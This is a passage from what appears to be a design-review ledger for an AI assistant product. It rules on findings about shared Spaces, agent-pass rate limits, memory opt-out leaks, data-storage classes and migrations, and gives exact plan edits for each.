     Per-user HydraDB accounts are decided (Q24); cloud users do not bring one, so the cloud needs a HydraDB account-provisioning API, an internal HydraDB ask.
     ```
     the text
     ```text
     Spaces (`d12bb83`) add collections that several users share, `<prefix>space_<id>` on the deployment key (`src/server/office/spaces/access.ts:90-107`); which account holds them once accounts are per user is part of this answer.
     ```


#### JR2B-19: Phase 4's teams duplicate and contradict the shipped Spaces

Covers: from F-SP-11

- Verdict: OWNER-DECISION (O15)
- Severity (judged): Medium
- Category: contradicted
- Plan location: 13.6.6 (13635-13663); WP96 (13829); 13.9.
- What I checked: D40 "Shipped names are canonical ... Later phases extend the shipped tables". Spaces ship as `protectedProcedure` with no flag (`src/server/api/routers/office/spaces/index.ts`), owner and member roles (`docs/spaces-consensus.md:11`, `:61`), automatic bot-line mirroring once `shareWork` is on (`src/server/office/spaces/bot-lines.ts:20-37`), on-request reads only (`agent/tools/space-search.ts:9-12`). 13.6.6 plans four roles, the Assistant gate, a per-team HydraDB account and preview-only sharing.
- Reasoning: D40 settles the names and tables (extend Spaces); which rules win is a product choice the owner made once for Spaces and the plan made differently for teams.
- Fix to apply:
  1. 13.6.6. Insert line after the line containing
     ```text
     #### 13.6.6 Teams, shared context, delegation and shared assistants (WP96, WP97)
     ```
     the paragraph
     ```text
     **Shipped first as Spaces.** `d12bb83` ships the concept on `main` as Spaces (`office_space*` tables, `src/server/office/spaces/`, `docs/bot-office.md` § Spaces): owner and member roles, any member invites, no Assistant gate or flag, one collection per space on the deployment key, a seated bot's lines shared automatically once its owner turns sharing on, reads only on request through `space_search`, and a membership check in code. Under D40 this chapter extends those tables and names; which of its rules replace the shipped ones is open (owner, O15), and so is WP97 (owner, O16).
     ```
  2. WP96. Insert line after the line containing
     ```text
     #### WP96. Teams, RBAC, team RLS and shared context [L] (M7, Teams)
     ```
     the text
     ```text
     Extends the shipped Spaces (`d12bb83`; D40; owner, O15).
     ```
  3. 14.3: row O15.


#### JR2B-20: Delegation and shared team assistants conflict with "a bot always belongs to its owner"

Covers: from F-SP-12

- Verdict: OWNER-DECISION (O16)
- Severity (judged): Low
- Category: owner-decision
- Plan location: 13.1 goal 4 (13481); 13.6.6 Delegation and Shared assistants (13661-13663); WP97 (13835).
- What I checked: `docs/spaces-consensus.md:12` ("A bot always belongs to its owner. Only the owner runs, pauses or chats with it", 4 of 4); `src/server/office/spaces/load-space.ts:96` gives other members' bots no action.
- Reasoning: WP97 would reverse a panel decision the owner adopted without saying so; only the owner can.
- Fix to apply: 14.3 row O16; the pointer is in JR2B-19 fix 1.


#### JR2B-21: Spaces share data between accounts before Phase 0, and invite acceptance is weaker than the plan's own bar

Covers: from F-SP-13

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: security
- Plan location: section 15 risk row (14087); 9.1 accounts (4506).
- What I checked: `src/server/office/spaces/invites.ts:158-160` skips the verified-email check when `NODE_ENV=development`; `:175-185` checks only the email match and `emailVerified`; no fresh session. The Spaces router has no flag.
- Reasoning: The risk row's "Production admits only the owner" is true of the Assistant, not of Spaces. The reviewer's "finding 1 can forge" is overstated: finding 1 is a takeover of the whole account, so Spaces add little on top; the real gaps are the development bypass and the missing fresh session that AC99.1 asks of team invites.
- Fix to apply:
  1. Section 15. Replace
     ```text
     Production admits only the owner; Phase 0 and the 9.4 guards before anyone else (D2); the smoke break's Phase 0 items (9.1) and O5 |
     ```
     with
     ```text
     Production admits only the owner to the Assistant; Phase 0 and the 9.4 guards before anyone else (D2); the smoke break's Phase 0 items (9.1) and O5. Spaces (`d12bb83`, not gated) already share data between accounts, so Phase 0's account-link fix (finding 1) and 9.1's Spaces items land before anyone beyond the owner accepts an invite |
     ```
  2. 9.1. Insert line after the line containing
     ```text
     - `bearer({ requireSignature: true })`, and `/device/token` returns the signed token (finding 19).
     ```
     the bullet
     ```text
     - A space invite is accepted only by a verified email in every environment (`src/server/office/spaces/invites.ts:158-160` skips the check under `NODE_ENV=development`, which a self-hoster running `pnpm dev` hits) and on a fresh session (D16), as AC99.1 asks of team invites.
     ```


#### JR2B-22: An agent pass is now a write credential into other tenants' context, and the memory route has no limiter

Covers: from F-SP-15, F-MEM-10; the 6.4 row and the `office_feed` limiter key are MERGED into R2-A agent passes

- Verdict: ACCEPT-MODIFIED (distinct sub-points)
- Severity (judged): Medium
- Category: security (cost and blast radius)
- Plan location: 6.4 (3225); WP0 limiter table (5072-5073).
- What I checked: `src/server/office/spaces/bot-lines.ts:20-37` mirrors pushed lines into every space where the user seated that bot with `shareWork` on. `src/server/office/memory-ingest.ts:41-43` authenticates with `minIntervalMs: 0`, and `:82` does not stamp `lastUsedAt`; `src/server/office/memory-payload.ts:10-11` allows 100 items and 2 MB a push; `src/server/api/routers/office/createAgentPass.ts:8-16` has no per-user cap. `docs/bot-office.md:83` documents the burst as deliberate.
- Reasoning: A per-pass key multiplies with every pass a user mints, so the key is the user; the numbers leave room for the documented catch-up burst. For Judge R2-A's 6.4 rewrite, the blast radius must say: "A pass also writes into other tenants' context: lines it pushes reach every space where the user seated that bot with sharing on (`src/server/office/spaces/bot-lines.ts:20-37`), where other members' `space_search`, space nights and morning emails read them."
- Fix to apply:
  1. WP0 limiter table. Insert line after the line containing
     ```text
     each night is up to 24 house-model calls plus the judge on the owner's keys |
     ```
     the rows
     ```text
     | `office_memory` | `office-memory:<userId>` | 60 pushes and 20 MB per hour (proposed; the documented catch-up burst fits, `docs/bot-office.md:83`) | `src/app/api/office/memory/route.ts:11-21`, before `ingestMemoryPush`: no interval applies today (`minIntervalMs: 0`, `src/server/office/memory-ingest.ts:41-43`), each push is up to 100 items and 2 MB written to HydraDB on the deployment key, and a user can create any number of passes (`src/server/api/routers/office/createAgentPass.ts:8-16`), so the key is the user, not the pass; at most 10 live passes per user (proposed) |
     | `space_smoke_break_now` | `smoke-break-now:space:<spaceId>` | 3 per day (proposed) | `src/server/api/routers/office/spaces/runSmokeBreakNow.ts:14-37` at `485cbf6`, before the job is dispatched: any member can start a night that runs on the house models and the space owner's Claude key and emails every member |
     ```
  2. Appendix B. Insert after row 44 (or the row 35 anchor):
     ```text
     | 45 | Medium | Outside-agent items pushed with an agent pass (`gb_*`) land untainted and unframed in the user's own collection, where `hydra_search` returns them to every chat; the route has no rate limit and a user can mint any number of passes | `src/server/office/memory-ingest.ts:41-43`, `:96-144`; `src/server/office/memory-documents.ts:23-60`; `agent/tools/hydra-search.ts:26-34`; `src/server/api/routers/office/createAgentPass.ts:8-16` (at `485cbf6`) | Phase 0 (9.1 framing, WP0 limiter); M1 (5.4.7 `gb_*` row, 9.4 item 6) |
     ```


#### JR2B-23: The Neon content classes miss what Spaces store

Covers: from F-SP-17

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Low
- Category: consistency (storage rule)
- Plan location: 8.1 (4104).
- What I checked: `src/server/office/spaces/bot-lines.ts:116` (120 characters of each line as `office_space_item.label`), `agent/tools/space-search.ts:65` (query in `office_space_event.label`), `office_space_seat.headline` (`load-space.ts` selects it), space nights stored in `office_smoke_break` with `spaceId`.
- Reasoning: 8.1 claims an exhaustive list; these are short labels and one table already in class (1). `office_space_invite.email` is an identifier, not content, so it is left out.
- Fix to apply:
  1. 8.1. Replace
     ```text
     and the latest pushed status, `office_feed.snapshot`.
     ```
     with
     ```text
     and the latest pushed status, `office_feed.snapshot`; since `d12bb83`, the Spaces labels `office_space_item.label` (120 characters of a share title or bot line, `src/server/office/spaces/bot-lines.ts:116`), `office_space_event.label` (log lines, never an agent's query, 9.1) and `office_space_seat.headline`, and the space nights in `office_smoke_break` (rows with `spaceId`).
     ```


#### JR2B-24: The shipped inventory, `CronJob.kind` and the migration baseline miss Spaces and memory ingest

Covers: from F-SP-18

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Low
- Category: correctness
- Plan location: D40 (137); 9.3 (4570); migration baseline (4159).
- What I checked: `src/server/office/spaces/smoke-break-job.ts:13-14` (`office_space_smoke_break`, `30 4 * * *`); `run-single-job.ts:329-341`; `prisma/migrations/20261029090000_office_spaces/migration.sql` (seven tables, `office_feed.tokenHash` and `tokenHint` dropped at `:39-40`, `CronJob.spaceId` at `:43`, `office_smoke_break.spaceId` at `:46`); `20261029110000_office_memory_ingest` (`memoryCount`, `lastMemoryAt`). The memo line 31 sub-point is fixed in JR2B-17. The smoke-break citations the reviewer flags (`run.ts:482-497`) all say "at `bb9c90c`", so they are not wrong. If Judge R2-A adds a 9.3 row or a baseline row for agent passes, keep one.
- Fix to apply:
  1. 9.3. Insert line after the line containing
     ```text
     | Thread reads the Office and Radar | `bb9c90c` |
     ```
     the rows
     ```text
     | Spaces: shared brains, agent passes, `space_search` with the send check, the space smoke break (not gated) | `d12bb83`, `087c378` | `src/server/office/spaces/`, `src/server/api/routers/office/spaces/`, `src/server/office/agent-pass.ts`, `agent/space-send-check.ts`, `agent/tools/space-search.ts`; `office_space*`, `office_agent_pass` | D4, D6, D34, D36, D40 | Table A row A25c; 9.1's Spaces items; RLS (8.2.3) and deletion (6.7); O5, O6, O14, O15 |
     | Outside-agent memory ingest (not gated) | `fea0124`, `705dd4d` | `src/app/api/office/memory/route.ts`, `src/server/office/memory-ingest.ts`, `memory-documents.ts`, `scripts/import-grok-bot-cache.mjs` | D6, D36 | Taint (5.4.7 `gb_*` row, 9.4 item 6), the limiter (WP0), deletion and export by id (WP11, 11.6.6) |
     | Memory on by default with a per-request opt-out | `f47bcbb` | `agent/memory-opt-out.ts`, `agent/system-prompt.ts:149-183`, `agent/tools/memory-search.ts:92-137` | D9, D10 | The opt-out marker (5.4.6), the envelope's `memoryNotice` (WP5b), `failed` in `recallForTurn` (WP7) |
     ```
  2. D40. Replace
     ```text
     `office_smoke_break` from `src/server/office/smoke-break/job.ts:12`, with `task_routine` added in Phase 2)
     ```
     with
     ```text
     `office_smoke_break` from `src/server/office/smoke-break/job.ts:12`, since `d12bb83` `office_space_smoke_break` with `CronJob.spaceId` from `src/server/office/spaces/smoke-break-job.ts:13`, with `task_routine` added in Phase 2)
     ```
  3. D40. Replace
     ```text
     (`prisma migrate dev` stamps the time; `20261028130000_office_smoke_break_notes` at `bb9c90c`)
     ```
     with
     ```text
     (`prisma migrate dev` stamps the time; `20261029110000_office_memory_ingest` at `485cbf6`)
     ```
  4. Baseline. Insert line after the line containing
     ```text
     | `20261028130000_office_smoke_break_notes` | `office_smoke_break.notes` (`c20b27d`) | The smoke break's quiet reasons, under the table's rules above |
     ```
     the rows
     ```text
     | `20261029090000_office_spaces` | `office_space`, `office_space_member`, `office_space_invite`, `office_space_seat`, `office_space_item`, `office_space_event`, `office_agent_pass` (existing feed tokens copied into passes; `office_feed.tokenHash` and `tokenHint` dropped), `CronJob.spaceId`, `office_smoke_break.spaceId` (`d12bb83`) | Spaces: membership tables under RLS (8.2.3), cleaned up by deletion (6.7); agent passes: a user-keyed tenant table |
     | `20261029110000_office_memory_ingest` | `office_feed.memoryCount`, `lastMemoryAt` (`fea0124`) | Counters only; the content is in HydraDB |
     ```


#### JR2B-25: "Don't save this" holds for one request, but nothing records it, so the flush, compaction and v2 extraction store it anyway

Covers: from F-MEM-1; merged: F-MEM-2

- Verdict: ACCEPT-MODIFIED
- Severity (judged): High
- Category: privacy
- Plan location: 5.4.5 directive rule (2212); 5.4.6 (2261, 2269, 2280); 10.8 migration 1 (6240); 9.1.
- What I checked: `agent/setup.ts:527` marks only incognito rows `hidden`; `:206` computes `memoryOptedOut`; `:746` skips only `recordTurn`; `:764` runs `runPostResponseTasks` regardless, which runs the memory flush (`agent/context/build-context.ts:310`) and compaction, whose summary goes to HydraDB memory with `infer: true` (`agent/compaction/run-compaction.ts:186-190`). `agent/tools/index.ts:73-91` drops only the memory tools; `knowledge_ingest` and `knowledge_add_url` stay. The plan's extraction window (2280) excludes hidden, flush and cron rows but not opted-out rows; the hot-path regex (2261) includes "remember" and "never", which main's own opt-out phrasings contain (`agent/memory-opt-out.ts:12-28`).
- Reasoning: v2's extraction would systematically store what the user said not to, and main already leaks it through the flush and compaction. F-MEM-2 is absorbed: once extraction skips opted-out rows, the directive rule cannot turn them into a standing preference, and one sentence closes the hot-path trigger.
- Fix to apply:
  1. 5.4.6. Append (same line) after
     ```text
     Extraction skips hidden rows, so incognito turns (persisted as hidden, `setup.ts:490-505`) are never remembered.
     ```
     the text
     ```text
     A request that opts out of memory (`agent/memory-opt-out.ts:12-28`, `f47bcbb`) is persisted as a regular row (`agent/setup.ts:527` hides only incognito rows), so its user row and the assistant row it produced carry `Message.memoryOptOut = true`, and extraction (hot and episode), `saveConversationToBucket`, the memory flush and compaction's HydraDB write leave them out; the opted-out request also loses `knowledge_ingest`, `knowledge_add_url`, `memory_update` and `memory_forget`.
     ```
  2. 10.8 migration 1. Insert line after the line containing
     ```text
     + taintSources String[] @default([])      // e.g. ["gmail","googlecalendar"], ["telegram_forward"], ["voice_intent"]
     ```
     the line
     ```text
     + memoryOptOut Boolean  @default(false)   // the request said not to use memory (agent/memory-opt-out.ts); extraction, the flush and compaction leave the row out
     ```
  3. 5.4.5. Append (same line) after
     ```text
     Facts, episodes and commitments do not need a directive.
     ```
     the text
     ```text
     A message that `memoryOptOut` matches is never a directive and never triggers the hot path, even when it contains "remember" or "never" (`agent/memory-opt-out.ts:12-28`).
     ```
  4. 9.1. Insert line after the line containing
     ```text
     Telegram sends disable link previews (`src/server/clients/telegram.ts:26-38`); the web renderer shows remote markdown images as links.
     ```
     the bullet
     ```text
     - A request that opts out of memory (`f47bcbb`) also skips the post-turn memory flush, its rows stay out of the compaction summary written to HydraDB, and it loses `knowledge_ingest` and `knowledge_add_url` (today only `recordTurn` is skipped, `agent/setup.ts:746`, while `runPostResponseTasks` at `:764` runs the flush, `agent/context/build-context.ts:310`, compaction mirrors its summary with `infer: true`, `agent/compaction/run-compaction.ts:186-190`, and `agent/tools/index.ts:73-91` drops only the memory tools).
     ```


#### JR2B-26: 5.1.7 says the thread is "always recorded and remembered"; main's per-request opt-out applies there too

Covers: from F-MEM-3

- Verdict: ACCEPT-MODIFIED (no owner decision)
- Severity (judged): Low
- Category: correctness
- Plan location: 5.1.7 (1166).
- What I checked: `agent/setup.ts:203-207` computes the opt-out for every source and conversation kind; `CLAUDE.md` states the opt-out as shipped behaviour. D7's "never incognito" rests on ordered turns for typed confirms, and opted-out requests still persist `Message` rows.
- Reasoning: The opt-out is the owner's newer shipped choice and does not touch D7's reason, so D40 (main is the baseline) settles the wording; no owner question is needed.
- Fix to apply:
  1. 5.1.7. Replace
     ```text
     the Assistant thread on every channel and the brief are always recorded and remembered.
     ```
     with
     ```text
     the Assistant thread on every channel and the brief are always recorded, and remembered unless a single request says not to use memory (`agent/memory-opt-out.ts`, `f47bcbb`), which skips recall, the memory tools and the turn document for that request only (`agent/setup.ts:203-207`, `:746`).
     ```


#### JR2B-27: Recall now has a fast-failure retry and a `failed` signal that WP3 and `recallForTurn` do not model

Covers: from F-MEM-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: reliability
- Plan location: WP3 (5233); WP7 (5481).
- What I checked: `agent/tools/memory-search.ts:92` (`QUICK_FAILURE_MS = 2_000`), `:97` (function start, the plan cites `:85-118`), `:126` (retry when the first failure is fast), `:135` (`failed: true`); `agent/system-prompt.ts:180-183`, `:411` (`RECALL_FAILED_NOTE`).
- Reasoning: WP3 already says "overall", which spans the retry if one signal covers both attempts; the modification makes that explicit instead of assuming a doubled cap. `recallForTurn` must keep main's distinction between "nothing relevant" and "HydraDB down".
- Fix to apply:
  1. WP3. Replace
     ```text
     `searchMemoriesForContext` (`:85-118`) gets a 1,500 ms overall `AbortSignal.timeout`;
     ```
     with
     ```text
     `searchMemoriesForContext` (`:97-137` at `485cbf6`) gets a 1,500 ms overall `AbortSignal.timeout` that spans main's one fast-failure retry (`QUICK_FAILURE_MS`, `:92`, `:126`), so an abort is never retried and returns `failed: true`;
     ```
  2. WP7. Replace
     ```text
     taint: { tainted, sources, addresses }, lanes: RecallLanes, requestIds: string[] }`. It never throws.
     ```
     with
     ```text
     taint: { tainted, sources, addresses }, lanes: RecallLanes, requestIds: string[], failed: boolean }`. It never throws; `failed` is true when every lane errored or timed out, and the envelope then carries main's recall-failed note (`agent/system-prompt.ts:180-183`, `:411`), so the model calls `memory_search` or says memory is unreachable instead of answering as if nothing were remembered.
     ```


#### JR2B-28: Main's per-request memory text changes the prompt and the tool list, against WP5b's cache design, and pushes gated runs into taint

Covers: from F-MEM-5

- Verdict: ACCEPT-MODIFIED
- Severity (judged): Medium
- Category: consistency
- Plan location: 5.4.7 (2391); WP5b `buildTurnEnvelope` (5372).
- What I checked: `agent/system-prompt.ts:149-151` (memory by default: "then memory_search (or hydra_search ...)"), `:175` (`OPT_OUT_MEMORY_NOTE` replaces the memory section, chosen at `:357`), `:180` and `:411` (`RECALL_FAILED_NOTE` appended late in the prompt); `agent/tools/index.ts:73-76` drops two tool definitions on an opted-out request.
- Reasoning: Each of these varies the cached prefix the plan makes byte-identical, and the habitual `hydra_search` fallback would taint almost every gated run under 5.4.7. Keeping tools registered and refusing in code preserves the cache.
- Fix to apply:
  1. WP5b. Replace
     ```text
     `buildTurnEnvelope({ now, timezone, channel, memoryBlock, knowledgeLines, skills, pendingActions, pendingMemoryChanges, chainActions }) → string`
     ```
     with
     ```text
     `buildTurnEnvelope({ now, timezone, channel, memoryBlock, memoryNotice, knowledgeLines, skills, pendingActions, pendingMemoryChanges, chainActions }) → string`
     ```
  2. 5.4.7. Append (same line) after
     ```text
     The system prompt is then byte-identical across turns with different recall (a snapshot test extends `system-prompt.test.ts`).
     ```
     the text
     ```text
     Main's per-request memory notes move into the envelope as `memoryNotice: "opted_out" | "recall_failed" | null` (today `OPT_OUT_MEMORY_NOTE` replaces the memory section and `RECALL_FAILED_NOTE` is appended late in the prompt, `agent/system-prompt.ts:175-183`, `:357`, `:411`, `f47bcbb`); on an opted-out request gated runs keep the memory tools registered and refuse them in code, so the tool list stays byte-identical too. For gated profiles the memory section reads: check the `<memory>` block, then `memory_search`; use `hydra_search` when the user asks about documents, mail or past conversations; recalled data never settles an ambiguous person or address (today's default sends the model to `hydra_search` before most answers, `system-prompt.ts:149-151`, which would taint nearly every gated run).
     ```


#### JR2B-29: `gb_*` content cannot be deleted, exported or moved item by item, against D36

Covers: from F-MEM-11

- Verdict: ACCEPT-MODIFIED (no owner decision: D36 already decides that users can delete anything)
- Severity (judged): Medium
- Category: privacy
- Plan location: WP11 forget scopes (5643-5650); 11.6.6 export (9383); 11.6.5 copy table (9339).
- What I checked: `src/server/office/memory-ingest.ts:135-142` keeps only a count in Neon; `docs/bot-office.md:82` ("Nothing is stored in Neon but a count"); no per-item or per-pass delete exists; the export rationale calls these documents re-derivable, which they are not.
- Reasoning: A content-free id ledger, like `office_space_item` and the Sources ledger, makes forget, export and move possible without breaking the storage rule. The reviewer's `act_*` sub-point holds as well: 5.4.17 says those exist only in HydraDB, and 11.6.5 already copies them by id.
- Fix to apply:
  1. WP11. Replace
     ```text
     `{ conversationId } | { entityId } | { source: "gmail" | "googlecalendar" | "googledocs" | "slack" | "fireflies" | "hubspot" }`
     ```
     with
     ```text
     `{ conversationId } | { entityId } | { source: "gmail" | "googlecalendar" | "googledocs" | "slack" | "fireflies" | "hubspot" } | { agentPass: string } | { platform: string }`
     ```
  2. WP11 mapping table. Insert line after the line containing
     ```text
     entities whose handles all have provenance `inferred_own_calendar`. Turns off `fromCalendar` |
     ```
     the row
     ```text
     | Outside agent | Every `gb_*` document pushed with that agent pass, or from that platform, found through a content-free `office_memory_item` ledger (`hydraId`, `passId`, `platform`, `bot`, `createdAt`; migration 1) that `mirrorMemoryItems` writes for each accepted item (`src/server/office/memory-ingest.ts:96-144`), and strict-deleted; revoking a pass offers the same |
     ```
  3. 11.6.6 export. Replace
     ```text
     Sources records, activity and turn documents are not exported, because they are re-derivable from the providers and the conversations.
     ```
     with
     ```text
     Sources records and turn documents are not exported, because they are re-derivable from the providers and the conversations; app activity (`act_*`) and outside-agent items (`gb_*`) exist only in HydraDB, so they are exported by id, `gb_*` through the `office_memory_item` ledger.
     ```
  4. 11.6.5. Replace
     ```text
     | Bot Office documents (`office_*` and `office_line_*` from the feed, `smoke_*` from the smoke break) | HydraDB | Copied by id, like `act_*` |
     ```
     with
     ```text
     | Bot Office documents (`office_*` and `office_line_*` from the feed, `smoke_*` from the smoke break, `gb_*` from the memory route through the `office_memory_item` ledger) | HydraDB | Copied by id, like `act_*` |
     ```


#### JR2B-30: The Grok Bot backfill script defaults to the owner's production host

Covers: from F-MEM-13

- Verdict: ACCEPT
- Severity (judged): Low
- Category: correctness (self-host portability)
- Plan location: WP20 scan item (5969).
- What I checked: `scripts/import-grok-bot-cache.mjs:20-21` (`URL_BASE = process.env.OFFICE_URL ?? "https://www.thomasclaw.app"`, and a fixed macOS path).
- Fix to apply:
  1. WP20. Append (same line) after
     ```text
     the production URL baked into `mobile/eas.json` and `mobile/src/lib/api-url.ts:4` and repeated in the docs, and the Expo bundle id placeholder.
     ```
     the text
     ```text
     It also covers `scripts/import-grok-bot-cache.mjs`, which defaults to the production host (`:20-21` at `485cbf6`) and must require `OFFICE_URL` instead.
     ```


#### JR2B-31: Stale feed-token text, pass revocation on deletion, `office_agent_pass` in RLS

Covers: from F-SP-14; F-MEM-8 (pass revocation); F-MEM-9 (stale rows and the pass table's RLS group)

- Verdict: MERGED into R2-A agent passes
- Severity (judged): n/a here
- Distinct sub-points judged elsewhere: the memory route and `mirrorMemoryItems` in the tombstone lists (JR2B-16 fixes 2 and 3); the memory route as a session-less writer on the system-client list (JR2B-15 fix 2); the cross-tenant blast radius sentence for 6.4 (JR2B-22). Checked for R2-A: `prisma/migrations/20261029090000_office_spaces/migration.sql:1-40` (passes created, `office_feed.tokenHash` and `tokenHint` dropped); `office_agent_pass` cascades only from `User` (`prisma/schema.prisma:1572-1589`).


#### JR2B-32: QStash for memory jobs and the SDR's dependency on QStash

Covers: from F-MEM-12, F-SDR-8

- Verdict: MERGED into R2-A QStash
- Severity (judged): n/a here
- Note for R2-A: the SDR's weekday fires reach production through QStash (`docs/sdr-tasks.md:92`; `docs/sdr-go-live.md:17`), so removing it (Q50) would collapse about 25 fires a weekday into the 14:00 UTC sweep.

